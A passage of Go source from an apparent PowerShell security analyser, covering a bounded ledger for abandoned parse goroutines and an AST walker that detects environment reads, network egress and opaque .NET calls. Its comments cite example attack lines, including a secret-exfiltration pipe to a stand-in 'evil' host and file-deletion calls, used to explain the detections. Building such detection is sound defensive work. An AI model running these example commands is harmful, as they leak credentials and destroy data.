	Parse(src []byte) (*gotreesitter.Tree, error)
	SetTimeoutMicros(timeoutMicros uint64)
	SetCancellationFlag(flag *uint32)
}

// newTreeSitterParser builds the production parser for lang. It is a package
// variable so the ledger test can substitute a blocking fake; production code
// never reassigns it.
var newTreeSitterParser = func(lang *gotreesitter.Language) treeSitterParser {
	return gotreesitter.NewParser(lang)
}

// ===========================================================================
// Abandoned-parse ledger (ADR-0024)
// ===========================================================================

// maxAbandonedParses bounds the parse goroutines the deadline has abandoned
// that have not exited yet. An abandoned parse is not stopped — it stops at
// its next cancellation poll, and the grammar's recursive tree-materialisation
// paths can run for seconds between polls (see parseWithBudget) — so without
// a bound a stream of pathological sources under load accumulates goroutines
// that are each still burning CPU.
//
// The ledger counts abandonments, not concurrency: a budgeted parse that
// returns inside its budget never takes a slot, so the limit is invisible on
// an unloaded host however many analyses run at once. It takes effect only
// once the host has already failed to give three parses their budget: while
// three abandoned goroutines are outstanding, the next budgeted parse is
// refused ⊤ before it starts. The check is a plain read and the slot is taken
// later, by the deadline that abandons the parse, so parses that were already
// in flight when the third slot was taken may still be abandoned. The bound is
// therefore at most maxAbandonedParses plus the parses that were in flight at
// that moment, and it heals as the abandoned goroutines exit. The ledger is
// not a cumulative trip counter: a host that recovers parses normally again.
const maxAbandonedParses = 3

// abandonedLedgerT is the process-wide abandoned-parse ledger.
type abandonedLedgerT struct {
	// abandoned counts parse goroutines the deadline has abandoned that have
	// not exited yet. It is the one piece of mutable shared state SECURITY.md
	// sanctions on the analysis path (Concurrency & Resource Bounds): it
	// stores no source text, and its only effect on a report is to push a
	// refused parse toward ⊤.
	abandoned atomic.Int64
}

var abandonedLedger abandonedLedgerT

// count reports the ledger's current count and whether it is full. One read
// serves both the refusal decision and the refusal reason, so a ledger that is
// draining cannot produce a reason whose count is below the limit.
func (l *abandonedLedgerT) count() (abandoned int64, full bool) {
	abandoned = l.abandoned.Load()
	return abandoned, abandoned >= maxAbandonedParses
}

// parseAttempt tracks one budgeted parse's relation to the abandoned-parse
// ledger. The deadline and the parse goroutine race to be the first to leave
// the running state, and whichever wins decides whether the goroutine ever
// held a slot.
type parseAttempt struct {
	// state is one of attemptRunning, attemptAbandoned or attemptExited. mu
	// makes the state change and the ledger update one step, so the count can
	// never include a goroutine that has already exited (a phantom slot) or
	// exclude one that is still running.
	mu    sync.Mutex
	state uint8
}

const (
	attemptRunning uint8 = iota
	attemptAbandoned
	attemptExited
)

// abandon marks the attempt abandoned and takes a ledger slot, reporting
// whether it took one. False means the parse goroutine has already exited: it
// is not outstanding, so there is nothing to bound and no slot to take.
func (a *parseAttempt) abandon() bool {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.state != attemptRunning {
		return false
	}
	a.state = attemptAbandoned
	abandonedLedger.abandoned.Add(1)
	return true
}

// exit records that the parse goroutine has left the parser. When the deadline
// abandoned the parse first, it gives the ledger slot back; when the parse
// finished first, it never held one.
func (a *parseAttempt) exit() {
	a.mu.Lock()
	defer a.mu.Unlock()
	switch a.state {
	case attemptRunning:
		a.state = attemptExited
	case attemptAbandoned:
		abandonedLedger.abandoned.Add(-1)
		a.state = attemptExited
	}
}

// refusedParseReason is the ⊤ reason of a parse the ledger refused to start.
// It names the budget on purpose — the refusal is the budget's consequence
// under load: it can only follow three abandonments, and an abandonment only
// happens when the host could not give a parse its budget — so every consumer
// that classifies a budget ⊤ by its `µs budget` fragment
// (internal/testutil.ParseBudgetTop, ADR-0019/ADR-0022) classifies a refusal
// the same way: a host-load artifact to retry, never a result the analyser
// decided about the source. The word "abandoned" distinguishes it for a reader.
func refusedParseReason(abandoned int64) string {
	return fmt.Sprintf("parse refused: %d parses abandoned after exceeding their µs budget are still running (limit %d): treating source as ⊤",
		abandoned, maxAbandonedParses)
}

// parseStop explains why parseWithBudget returned without a tree. Exactly one
// field is set.
type parseStop struct {
	// timedOut: the wall-clock deadline fired and the parse goroutine was
	// abandoned (it keeps running until its next cancellation poll).
	timedOut bool
	// abandoned is the ledger count at a refusal: the abandoned parses that
	// were still outstanding when the ledger declined to start this one.
	abandoned int64
}

// parseWithBudget runs parser.Parse under a deadline the analyser itself
// enforces.
//
// gotreesitter's SetTimeoutMicros is only *advisory* in practice: the deadline
// is polled from the parse loop (every 1024 checks) and the recursive
// tree-materialisation paths — exactly the ones a nested or long single-line
// source drives — can run for seconds between polls. The parser does honour its
// caller-owned cancellation flag in the same places, so the deadline is enforced
// from the outside: the parse runs on its own goroutine, and when the deadline
// expires the caller returns a timeout immediately *and* raises the cancellation
// flag, so the abandoned parse stops at its next poll instead of running to the
// limits of the grammar.
//
// The abandoned goroutine is therefore not a leak in the channel sense — it
// writes to a buffered channel, so it never blocks and the tree it eventually
// builds is simply dropped — but it is still running, and it stays on the
// abandoned-parse ledger until it exits. Before starting a goroutine the
// caller consults the ledger; while maxAbandonedParses abandoned goroutines
// are outstanding it refuses the parse outright (a parseStop with abandoned
// set) instead of adding another (ADR-0024). A parse that returns inside its
// budget never takes a slot. The slot is taken by the deadline when it
// abandons the parse and given back when that abandoned goroutine exits; the
// two race over parseAttempt's state, so a goroutine that exits first leaves
// no phantom slot behind. Nothing is logged: the ledger is silent, and the
// refusal reason is its only observable output.
//
// timeoutMicros == 0 disables the enforcement (the race-detector build's
// advisory budget; see budget_race.go), in which case the parse is called
// in-line under the parser's deterministic node/iteration limits, and the
// ledger is not involved: no goroutine, nothing to abandon.
func parseWithBudget(parser treeSitterParser, src []byte, timeoutMicros uint64) (tree *gotreesitter.Tree, stop *parseStop, err error) {
	if timeoutMicros == 0 {
		tree, err = parser.Parse(src)
		return tree, nil, err
	}
	if abandoned, full := abandonedLedger.count(); full {
		return nil, &parseStop{abandoned: abandoned}, nil
	}
	var cancel uint32
	parser.SetCancellationFlag(&cancel)
	type parseResult struct {
		tree *gotreesitter.Tree
		err  error
	}
	done := make(chan parseResult, 1)
	attempt := &parseAttempt{}
	go func() {
		t, e := parser.Parse(src)
		// exit precedes the send: when the deadline finds the attempt already
		// exited, the result is on its way and the read below cannot block.
		attempt.exit()
		done <- parseResult{tree: t, err: e}
	}()
	timer := time.NewTimer(time.Duration(timeoutMicros) * time.Microsecond)
	defer timer.Stop()
	select {
	case r := <-done:
		return r.tree, nil, r.err
	case <-timer.C:
		// Ask the abandoned parse to stop, then report the budget as exhausted.
		// The flag is read by the parser with atomic.LoadUint32.
		atomic.StoreUint32(&cancel, 1)
		if attempt.abandon() {
			return nil, &parseStop{timedOut: true}, nil
		}
		// The goroutine exited first: the parse beat the deadline, never held a
		// slot, and its result is already on the channel. Reporting it keeps the
		// outcome from depending on which ready channel the select picked.
		r := <-done
		return r.tree, nil, r.err
	}
}

// ===========================================================================
// CST → normalized AST
// ===========================================================================

// walker lowers a gotreesitter CST into the normalized AST. The traversal is a
// full pre-order visit that recognises command, assignment, function and static
// .NET invocation nodes; anything else is descended into transparently.
type walker struct {
	lang *gotreesitter.Language
	src  []byte
	prog *Program
	// pipeSeq numbers the pipelines seen; pipeGroup is the group id stamped
	// onto the command statements currently being emitted (0 outside a
	// pipeline).
	pipeSeq   int
	pipeGroup int
	// stmts redirects statement emission while a sub-tree is walked into a
	// side list (an assignment's right-hand side) instead of the program's
	// top-level statement list. nil means top-level.
	stmts *[]*Stmt
	// inArg reports that the walker is inside a command's argument (a script
	// block): such a statement is not a stage of the enclosing pipeline, so it
	// must not be stamped with the pipeline group.
	inArg bool
	// skipRange reports that the walker is walking a control-flow header, where
	// the grammar parses a range expression (`1..3`, `1..$n`) as a command whose
	// name is the whole range: it is an expression, not an invocation, and must
	// not be lowered as an unknown command.
	skipRange bool
	// inExpr reports that the walker is descending through an expression
	// statement's value (`@(1,2)`, `$(1)`, `(Get-Date)`), where a nested
	// pipeline is part of the expression — not a statement — so its value is not
	// written to the output pipeline and must not be treated as one.
	inExpr bool
	// pmap is non-nil when normalizeSource rewrote the source before parsing:
	// pos() then maps parsed positions back onto the original source (see
	// front/ps/normalize.go).
	pmap *posMapper
}

// emit appends a statement to the current collection target.
func (w *walker) emit(s *Stmt) {
	// A command, a bare environment read or a pipeline-level redirection that
	// is a stage of a pipeline takes the pipeline's group id, so the lowerer
	// can carry the value's provenance to the stages that consume it.
	if (s.Kind == KindCommand || s.Kind == KindEnvRead || s.Kind == KindRedirect) && s.Pipe == 0 && !w.inArg {
		s.Pipe = w.pipeGroup
	}
	if w.stmts != nil {
		*w.stmts = append(*w.stmts, s)
		return
	}
	w.prog.Stmts = append(w.prog.Stmts, s)
}

// walkInto walks n with statement emission redirected into a fresh list and
// returns the collected statements.
func (w *walker) walkInto(n *gotreesitter.Node) []*Stmt {
	if n == nil {
		return nil
	}
	outer := w.stmts
	list := []*Stmt{}
	w.stmts = &list
	w.walk(n)
	w.stmts = outer
	if len(list) == 0 {
		return nil
	}
	return list
}

func (w *walker) walk(n *gotreesitter.Node) {
	if n == nil {
		return
	}
	switch n.Type(w.lang) {
	case "ERROR":
		// A statement-level ERROR the gate in ParseTimeout left to the walker.
		// Two shapes are handled here instead of a transparent descent, which
		// would either drop the un-bindable tail or report a broken source as
		// clean:
		//
		//   - the operand tail (salvageableOperandTail): the surviving
		//     statement is walked and reported, and the scattered path tail
		//     (`chmod 755 $Destination/pwsh`) degrades to an explicit ⊤ so the
		//     un-bindable argument is neither dropped nor guessed;
		//   - a statement-level fragment with no statement inside: walked
		//     transparently, and when nothing lowers from it, an explicit ⊤
		//     keeps the parse failure conservative.
		//
		// An ERROR inside a command's arguments stays on the transparent path:
		// the operand repair and the comma-array path own those, and they must
		// not gain a second degradation on top of the command's own.
		if !w.inArg {
			if strings.TrimSpace(n.Text(w.src)) == "" {
				// A recovery marker the grammar left empty: nothing to lower,
				// nothing to degrade.
				return
			}
			if tail, ok := salvageableOperandTail(n, w.lang, w.src); ok {
				w.walk(tailSurvivingStatement(n, w.lang))
				w.emit(&Stmt{Kind: KindTop, Pos: w.pos(n),
					Reason: fmt.Sprintf("an operand (%q) could not be parsed from the source", tail)})
				return
			}
			// Transparent descent: walk the children into a fresh list, then
			// append the lowered statements to the enclosing target. Nil
			// (`w.stmts == nil`) means top level — dereferencing outer there
			// would panic, so the append mirrors emit's own nil path. A
			// content-bearing child that lowered to nothing is a fragment the
			// grammar could not place: it must not vanish beside its lowered
			// siblings, so an explicit ⊤ states the parse failure —
			// degradation is loud, never a silent narrowing.
			outer := w.stmts
			list := []*Stmt{}
			w.stmts = &list
			junk := false
			for i := 0; i < n.ChildCount(); i++ {
				ch := n.Child(i)
				if ch == nil {
					continue
				}
				before := len(list)
				w.walk(ch)
				if len(list) == before && strings.TrimSpace(ch.Text(w.src)) != "" {
					junk = true
				}
			}
			w.stmts = outer
			if outer == nil {
				w.prog.Stmts = append(w.prog.Stmts, list...)
			} else {
				*outer = append(*outer, list...)
			}
			if len(list) == 0 || junk {
				w.emit(&Stmt{Kind: KindTop, Pos: w.pos(n),
					Reason: "a fragment of this statement could not be parsed from the source"})
			}
			return
		}
	case "function_statement":
		// A function body is opaque at the binding layer: record the name and
		// do NOT descend, so its body is not mistaken for executed code.
		w.function(n)
		return
	case "class_statement", "trap_statement", "param_block":
		// A class definition, a trap handler and a parameter block are each a
		// definition (or a deferred handler), not code executed at the point it
		// appears. Like a function body the walker does not descend into them —
		// their (conditionally executed) contents must not be reported as if
		// unconditional — but they must not be dropped either: ADR-0014 keeps
		// them opaque (⊤), so the statement lowers to ⊤ rather than to a
		// silently narrower effect set.
		w.emit(&Stmt{Kind: KindTop, Pos: w.pos(n), Reason: w.definitionReason(n)})
		return
	case "switch_statement":
		// A switch is not modelled: it can read a file (-File), evaluate a
		// condition and run any of its clauses, so it degrades to ⊤ rather than
		// producing nothing. The clauses are not descended into, so their
		// (conditionally executed) bodies are not reported as if unconditional.
		w.emit(&Stmt{Kind: KindTop, Pos: w.pos(n), Reason: w.switchReason(n)})
		return
	case "pipeline":
		// A pipeline node owns the pipeline chain (the stages) *and* the
		// redirections attached to the pipeline itself. Redirection is a
		// property of the pipeline, not of a command (specs/domains/
		// powershell-frontend.md): `$x > f` writes f although there is no
		// command stage to hang the redirection on, so the pipeline node — not
		// command() — is the place every redirection is collected.
		w.pipeline(n)
		return
	case "pipeline_chain":
		// A pipeline's stages share a group id so the lowerer can establish
		// the value flow between them — a network fetch piped into a
		// code-execution sink is the download cradle. A pipeline with fewer
		// than two stages carries no flow and is walked transparently.
		w.pipelineNode(n)
		return
	case "command":
		if w.skipRange && isRangeExpr(n, w.lang, w.src) {
			// A range expression in a control-flow header, not an invocation.
			return
		}
		c := w.command(n)
		w.emit(&Stmt{Kind: KindCommand, Pos: c.Pos, Cmd: c})
		w.maybeDeclareAlias(c)
		// Descend into the command's own children with the in-argument mark
		// set: an argument may itself carry an assignable expression —
		// Remove-Item ($x = Get-Content f) — whose inner statements must still
		// be recognised, but a statement inside an argument (a script block the
		// command may never run) is not a stage of the enclosing pipeline, so
		// it must not inherit the pipeline group.
		outerArg := w.inArg
		w.inArg = true
		for i := 0; i < n.ChildCount(); i++ {
			w.walk(n.Child(i))
		}
		w.inArg = outerArg
		return
	case "assignment_expression":
		// The assignment owns its right-hand side: the RHS is walked into
		// Assign.RHS (not the enclosing statement list), so the lowerer runs it
		// before the assignment binds its value. This case RETURNS — a
		// transparent descent would lower the RHS commands twice.
		if a := w.assignment(n); a != nil {
			w.emit(&Stmt{Kind: KindAssignment, Pos: a.Pos, Assign: a})
		}
		return
	case "invokation_expression":
		// A static .NET invocation [Type]::Method(...) is opaque: it can do
		// anything, so it lowers to ⊤. This covers [ScriptBlock]::Create.
		w.emit(&Stmt{Kind: KindTop, Pos: w.pos(n), Reason: w.staticInvocation(n)})
		// A member download/upload call (WebClient.DownloadFile and its
		// siblings) on a receiver of unknown type is a network egress the ⊤
		// above covers only as "unknown code ran": the fact itself is stated,
		// so a script that downloads is never under-reported to a report with
		// no network effect at all (spec §11.5, roadmap T0.3).
		if name, ok := memberNetMethod(n, w.lang, w.src); ok {
			w.emit(&Stmt{Kind: KindNetEgress, Pos: w.pos(n), Reason: name})
		}
		// Fall through: arguments may carry inner statements; the ⊤ effect
		// above already covers them soundly.
	case "if_statement":
		// The conditional owns its bodies: they are walked into structured
		// arms so the lowerer can fork Σ per branch. No transparent descent —
		// the bodies must not be lowered twice.
		if s := w.ifStatement(n); s != nil {
			w.emit(s)
		}
		return
	case "foreach_statement", "for_statement", "while_statement", "do_statement":
		if s := w.loopStatement(n); s != nil {
			w.emit(s)
		}
		return
	case "try_statement":
		if s := w.tryStatement(n); s != nil {
			w.emit(s)
		}
		return
	}
	for i := 0; i < n.ChildCount(); i++ {
		w.walk(n.Child(i))
	}
}

// pipeline walks a `pipeline` node: the pipeline chain (the stages) plus the
// redirections attached to the pipeline itself. A redirection is a property of
// the pipeline, so `> f` on an expression pipeline — `$x > f`, `(Get-Date) > f`,
// `"x" > f` — writes f even though no command stage exists to carry it.
//
// A pipeline with `&&`/`||` carries one pipeline_chain per branch
// (`(pipeline (pipeline_chain A) (pipeline_chain_tail) (pipeline_chain B))`).
// Both branches are reachable — the operator selects by the LHS exit status,
// which the analysis cannot know — so every branch is lowered as its own
// statement sequence. Walking only the first chain silently dropped the second
// (Finding 3). The pipeline's redirection belongs to its output, so only the
// last chain carries it.
func (w *walker) pipeline(n *gotreesitter.Node) {
	chains := directChildren(n, "pipeline_chain", w.lang)
	var redirs []*Redirect
	for _, ch := range chains {
		redirs = append(redirs, w.pipelineRedirs(ch)...)
	}
	redirs = append(redirs, w.pipelineRedirs(n)...)
	if len(chains) == 0 {
		// A redirection-only pipeline: nothing to lower but its redirections.
		w.emitRedirect(redirs, w.pos(n))
		for i := 0; i < n.ChildCount(); i++ {
			if ch := n.Child(i); ch != nil && ch.Type(w.lang) != "redirections" {
				w.walk(ch)
			}
		}
		return
	}
	if len(chains) == 1 {
		w.lowerPipelineChain(chains[0], redirs, w.pos(n), true)
		return
	}
	for i, ch := range chains {
		w.lowerPipelineChain(ch, redirs, w.pos(n), i == len(chains)-1)
	}
}

// lowerPipelineChain lowers one pipeline_chain of a `&&`/`||` pipeline. A chain
// with fewer than two command stages is an expression statement when it is at
// the top level; inside an assignment's right-hand side, a control-flow header
// or an argument the value is consumed (bound, iterated, passed) — never
// printed — so the transparent walk must stay there. lastChain reports whether
// the chain is the pipeline's output stage, which is what the pipeline's
// redirection writes.
func (w *walker) lowerPipelineChain(chain *gotreesitter.Node, redirs []*Redirect, pos Pos, lastChain bool) {
	if len(directChildren(chain, "command", w.lang)) < 2 {
		if w.stmts == nil && !w.inArg && !w.inExpr {
			// A chain of one command fed by an expression stage that reads the
			// environment (`$env:X | iwr …`, `$env:X > f`) is still a pipeline:
			// give it a group id so the lowerer can carry the stage's
			// provenance into the command and the pipeline's redirection
			// (Finding 109). A plain single command must stay outside any
			// pipeline group: the lowerer reads a non-zero group on a
			// write-without-operand as "acting on pipeline input" and widens
			// it to ⊤.
			if len(envRefsInChain(chain, w.lang, w.src)) > 0 {
				w.pipeSeq++
				prevGroup := w.pipeGroup
				w.pipeGroup = w.pipeSeq
				w.expressionStatement(chain, redirs)
				w.pipeGroup = prevGroup
				return
			}
			w.expressionStatement(chain, redirs)
			return
		}
		for i := 0; i < chain.ChildCount(); i++ {
			w.walk(chain.Child(i))
		}
		// A nested pipeline's redirection still writes (or reads) its file:
		// `$x = Get-Date > f` and `if ($x > f) { … }` both act on f.
		if lastChain {
			w.emitRedirect(redirs, pos)
		}
		return
	}
	w.pipeStages(chain)
	if lastChain {
		// The pipeline's own redirection (its output stream) is lowered after
		// the stages that produce that output.
		w.emitRedirect(redirs, pos)
	}
}

// expressionStatement lowers a statement that is a bare expression: its value
// is written to the output pipeline and any redirection attached to the
// pipeline writes (or reads) its file.
//
// Only an expression that is *provably* a string literal is normalised to
// Write-Output; every other shape is either walked (so a command, an assignment
// or a static .NET invocation inside it is lowered as usual) or, when it is a
// shape the walker does not model, degraded to ⊤. An expression statement that
// vanished instead would be a silent miss: `[IO.File]::Delete("C:\d")`,
// `[Diagnostics.Process]::Start("cmd.exe")` and a method call on a variable all
// execute arbitrary .NET code and must never report nothing (SECURITY.md
// no-silent-miss invariant).
func (w *walker) expressionStatement(chain *gotreesitter.Node, redirs []*Redirect) {
	if c := w.literalOutput(chain); c != nil {
		// A redirected literal never reaches stdout: the redirection carries it
		// into the file, so the Write-Output stage keeps the redirs and the
		// lowerer reports the write instead of the Stdio effect.
		c.Redirs = redirs
		w.emit(&Stmt{Kind: KindCommand, Pos: c.Pos, Cmd: c})
		return
	}
	before := len(w.prog.Stmts)
	// A bare `$env:NAME` value (a variable, a quoted string, a member/element
	// read, an operator expression over them) reads the environment on its way
	// into the pipeline: `$env:AWS_SECRET_ACCESS_KEY | iwr http://evil` sends
	// the secret as the request body, and the read is as real as the one the
	// same reference performs in a command argument. Without this the inert
	// expression vanished from the AST, so the EnvRead — and with it the
	// secret source of the exfiltration pair — was never reported (Finding 109).
	// It is emitted before the chain is walked, so the stages that consume the
	// value are lowered after the read they consume.
	if refs := envRefsInChain(chain, w.lang, w.src); len(refs) > 0 {
		w.emit(&Stmt{Kind: KindEnvRead, Pos: w.pos(chain), EnvReads: refs})
	}
	prevExpr := w.inExpr
	w.inExpr = true
	for i := 0; i < chain.ChildCount(); i++ {
		if ch := chain.Child(i); ch != nil && ch.Type(w.lang) != "redirections" {
			w.walk(ch)
		}
	}
	w.inExpr = prevExpr
	if len(w.prog.Stmts) == before {
		// Nothing modelled in the expression: the value it evaluates to decides
		// whether it can run code. A branching or unknown shape is ⊤.
		if val := pipelineValueNode(chain, w.lang); val == nil || !isInertExpression(val, w.lang, w.src) {
			w.emit(&Stmt{Kind: KindTop, Pos: w.pos(chain),
				Reason: "expression statement is not modelled: " + w.exprText(chain)})
		}
	}
	w.emitRedirect(redirs, w.pos(chain))
}

// envRefsInChain lists the environment variables the expression stages of a
// pipeline chain read: every direct child that is not a command or its
// redirections (the `$env:NAME`/`"$env:NAME"`/`($env:NAME)` stage feeding the
// pipeline, and the operator expressions built over it). A command's own
// `$env:` references are reported by the lowerer's argument walk, so command
// nodes are skipped here rather than scanned twice.
func envRefsInChain(chain *gotreesitter.Node, lang *gotreesitter.Language, src []byte) []string {
	if chain == nil {
		return nil
	}
	var names []string
	for i := 0; i < chain.ChildCount(); i++ {
		ch := chain.Child(i)
		if ch == nil || !ch.IsNamed() {
			continue
		}
		switch ch.Type(lang) {
		case "command", "redirections":
			continue
		}
		names = append(names, envRefsInNode(ch, lang, src)...)
	}
	return names
}

// envRefsInNode lists the environment variables an expression node reads: every
// `$env:NAME`/`${env:NAME}` reference in its source text outside a
// single-quoted literal. A single-quoted string literal is fully literal, so
// it reads nothing; an expandable string interpolates, so its text is scanned
// whole (a `'` inside it is an ordinary character). Other expression shapes
// (a variable, a parenthesised/sub-expression, an operator expression) are
// scanned with single-quoted spans skipped, because there a quoted substring
// is a literal.
func envRefsInNode(n *gotreesitter.Node, lang *gotreesitter.Language, src []byte) []string {
	if n == nil {
		return nil
	}
	switch n.Type(lang) {
	case "string_literal":
		return nil
	case "expandable_string_literal":
		return envRefsInText(n.Text(src), false)
	default:
		return envRefsInText(n.Text(src), true)
	}
}

// envRefsInText scans text for `$env:NAME` and `${env:NAME}` references and
// returns the names in order of appearance. skipSingleQuotes drops
// single-quoted spans, which are literal in argument mode; a double-quoted
// string's inner text passes false because there a `'` is an ordinary
// character. Matching is case-insensitive, as PowerShell variable names are.
func envRefsInText(text string, skipSingleQuotes bool) []string {
	var names []string
	lower := strings.ToLower(text)
	for i := 0; i < len(lower); i++ {
		c := lower[i]
		switch {
		case c == '\'' && skipSingleQuotes:
			i++
			for i < len(lower) && lower[i] != '\'' {
				i++
			}
		case c == '`':
			i++
		case c == '$':
			lo, hi := scanEnvRef(lower[i:])
			if hi > lo {
				names = append(names, text[i+lo:i+hi])
				i += hi - 1
			}
		}
	}
	return names
}

// scanEnvRef interprets a `$` reference at the start of s (already lower-cased
// for matching) and returns the [lo, hi) bounds of the environment variable
// name it denotes within s. An empty range means the `$` is not an
// environment reference. `$env:NAME` names NAME at [5, 5+len); `${env:NAME}`
// names it inside the braces.
func scanEnvRef(s string) (lo, hi int) {
	if len(s) >= 6 && s[1] == 'e' && s[2] == 'n' && s[3] == 'v' && s[4] == ':' {
		_, w := scanVarName(s[5:])
		if w == 0 {
			return 0, 0
		}
		return 5, 5 + w
	}
	if len(s) >= 7 && s[1] == '{' && s[2] == 'e' && s[3] == 'n' && s[4] == 'v' && s[5] == ':' {
		if end := strings.IndexByte(s[6:], '}'); end > 0 {
			inner := s[6 : 6+end]
			if _, w := scanVarName(inner); w == len(inner) {
				return 6, 6 + end
			}
		}
	}
	return 0, 0
}

// exprText renders an expression node's source text for a ⊤ reason, shortened
// so a huge expression does not bloat the report.
func (w *walker) exprText(n *gotreesitter.Node) string {
	t := strings.TrimSpace(n.Text(w.src))
	if len(t) > 80 {
		t = t[:80] + "…"
	}
	return t
}

// pipelineRedirs collects the `redirection` nodes attached to a pipeline (its
// `redirections` child). A redirection written inside a command's element list
// belongs to that command and is collected by elements() instead.
func (w *walker) pipelineRedirs(n *gotreesitter.Node) []*Redirect {
	var out []*Redirect
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		if ch == nil || ch.Type(w.lang) != "redirections" {
			continue
		}
		for j := 0; j < ch.ChildCount(); j++ {
			if r := ch.Child(j); r != nil && r.Type(w.lang) == "redirection" {
				out = append(out, w.redirect(r))
			}
		}
	}
	return out
}

// emitRedirect records the redirections of a pipeline that carries no command
// stage. The lowerer lowers them as their own statement: a write of the target
// file, so the effect participates in scoring and policy like any other write.
func (w *walker) emitRedirect(rs []*Redirect, pos Pos) {
	if len(rs) == 0 {
		return
	}
	w.emit(&Stmt{Kind: KindRedirect, Pos: pos, Redirs: rs})
}

// pipeStages walks a multi-stage pipeline under a shared group id.
func (w *walker) pipeStages(chain *gotreesitter.Node) {
	w.pipeSeq++
	prevGroup, prevArg := w.pipeGroup, w.inArg
	w.pipeGroup, w.inArg = w.pipeSeq, false
	for i := 0; i < chain.ChildCount(); i++ {
		ch := chain.Child(i)
		if ch == nil {
			continue
		}
		// An expression stage that reads the environment (`$env:X | Out-String |
		// iwr …`) carries its read into the pipeline like the single-stage form
		// in expressionStatement does (Finding 109); its own statements, if
		// any, are still walked below.
		if ch.IsNamed() && ch.Type(w.lang) != "command" {
			if refs := envRefsInNode(ch, w.lang, w.src); len(refs) > 0 {
				w.emit(&Stmt{Kind: KindEnvRead, Pos: w.pos(ch), EnvReads: refs})
			}
		}
		w.walk(ch)
	}
	w.pipeGroup, w.inArg = prevGroup, prevArg
}

// pipelineNode walks a pipeline chain's stages under a shared group id (stamped
// onto the command statements by emit) so the lowerer can establish the value
// flow between stages. A chain with fewer than two direct command stages carries
// no flow and is walked transparently.
func (w *walker) pipelineNode(n *gotreesitter.Node) {
	if len(directChildren(n, "command", w.lang)) < 2 {
		if w.stmts == nil && !w.inArg {
			if c := w.literalOutput(n); c != nil {
				w.emit(&Stmt{Kind: KindCommand, Pos: c.Pos, Cmd: c})
				return
			}
		}
		for i := 0; i < n.ChildCount(); i++ {
			w.walk(n.Child(i))
		}
		return
	}
	w.pipeStages(n)
}

// literalOutput recognises a pipeline whose only content is a string literal
// with no embedded subexpression and no command ("Installation is not
// implemented…"). PowerShell writes such a statement's value to the output
// pipeline — unconsumed at the top level, that is the host's stdout — so the
// statement is normalized to its semantic equivalent, Write-Output <literal>,
// and the lowerer reports the same Stdio effect it reports for echo.
//
// The proof is deliberately strict: the pipeline must *be* a string literal —
// one named-child chain from the chain node down to the string_literal node —
// not merely contain one. A pipeline that also carries an expression node
// (`[IO.File]::Delete("C:\d")`, `[scriptblock]::Create("…")`, a method call)
// returns nil, so the caller descends and the ⊤ of the static invocation is
// reported instead of a fabricated Write-Output.
func (w *walker) literalOutput(chain *gotreesitter.Node) *Command {
	if hasDescendantType(chain, w.lang, "command") {
		return nil
	}
	val := pipelineValueNode(chain, w.lang)
	if val == nil || val.Type(w.lang) != "string_literal" {
		return nil
	}
	text := val.Text(w.src)
	if strings.Contains(text, "$(") {
		// An expandable string may embed subexpressions; keep the transparent
		// walk so their inner statements are still recognised.
		return nil
	}
	pos := w.pos(val)
	return &Command{
		Pos:      pos,
		Text:     text,
		Name:     "Write-Output",
		NameWord: &Word{Pos: pos, Text: "Write-Output", Literal: true},
		Args:     []*Word{{Pos: pos, Text: text, Literal: true}},
	}
}

// valueChainTypes are the expression node types the grammar layers between a
// pipeline chain and the value it evaluates to (`pipeline_chain` →
// logical_expression → … → unary_expression → <value>). unwrapValue follows
// them while each node has exactly one named child.
var valueChainTypes = map[string]bool{
	"pipeline":                  true,
	"pipeline_chain":            true,
	"logical_expression":        true,
	"bitwise_expression":        true,
	"comparison_expression":     true,
	"additive_expression":       true,
	"multiplicative_expression": true,
	"format_expression":         true,
	"range_expression":          true,
	"array_literal_expression":  true,
	"unary_expression":          true,
}

// pipelineValueNode returns the node that carries the value of a single-stage
// expression pipeline: the chain is unwrapped through the grammar's operator
// layer while every level has exactly one named child. A chain that branches
// (a command, two operands, a nested pipeline) yields nil — the value is then
// not a single expression and must not be collapsed into one.
func pipelineValueNode(chain *gotreesitter.Node, lang *gotreesitter.Language) *gotreesitter.Node {
	cur := chain
	for cur != nil && valueChainTypes[cur.Type(lang)] {
		var named []*gotreesitter.Node
		for _, ch := range namedChildren(cur) {
			if ch.Type(lang) == "redirections" {
				continue // a redirection is not part of the value
			}
			named = append(named, ch)
		}
		if len(named) != 1 {
			return nil
		}
		cur = named[0]
	}
	return cur
}

// inertExprTypes are the node types a top-level expression statement may be
// built from without being able to execute code: the operator/structure layer
// of the expression grammar, the value literals, and the value reads
// (a variable, a property, an element). Every other node type — in particular
// an invokation_expression, a method call on an object, a script block or an
// unknown future shape — makes the statement ⊤, so an expression the walker
// does not model can never disappear from the report.
var inertExprTypes = map[string]bool{
	// structure / operators
	"program": true, "statement_list": true, "pipeline": true, "pipeline_chain": true,
	"logical_expression": true, "bitwise_expression": true, "comparison_expression": true,
	"additive_expression": true, "multiplicative_expression": true, "format_expression": true,
	"range_expression": true, "array_literal_expression": true, "unary_expression": true,
	"parenthesized_expression": true, "sub_expression": true, "array_expression": true,
	"hash_literal_expression": true, "hash_literal_body": true, "hash_entry": true,
	"key_expression": true, "cast_expression": true, "expression_with_unary_operator": true,
	"type_literal": true, "type_spec": true, "type_name": true, "type_identifier": true,
	// values
	"string_literal": true, "expandable_string_literal": true,
	"verbatim_string_characters": true, "verbatim_here_string_characters": true,
	"expandable_here_string_characters": true,
	"integer_literal":                   true, "hex_integer_literal": true, "real_literal": true,
	"decimal_integer_literal": true, "variable": true,
	// value reads that execute nothing
	"member_access": true, "element_access": true, "simple_name": true,
	"generic_token": true,
}

// isInertExpression reports whether n is built only from inertExprTypes, i.e.
// evaluating it cannot run code. A string literal that embeds a subexpression
// (`"$(Remove-Item C:\d)"`) is not inert: the subexpression is executed.
func isInertExpression(n *gotreesitter.Node, lang *gotreesitter.Language, src []byte) bool {
	if n == nil {
		return true
	}
	if !n.IsNamed() {
		return true
	}
	t := n.Type(lang)
	if !inertExprTypes[t] {
		return false
	}
	if (t == "expandable_string_literal" || t == "expandable_here_string_characters") &&
		strings.Contains(n.Text(src), "$(") {
		return false
	}
	for i := 0; i < n.ChildCount(); i++ {
		if !isInertExpression(n.Child(i), lang, src) {
			return false
		}
	}
	return true
}

// isRangeExpr reports whether n is the grammar's encoding of a PowerShell range
// expression (`1..3`, `1..$n`): the grammar parses the range as a *command*
// whose name is the whole range text. A range is an expression, not an
// invocation, so a range in a control-flow header must not be lowered as an
// unknown command (which would fabricate a ⊤).
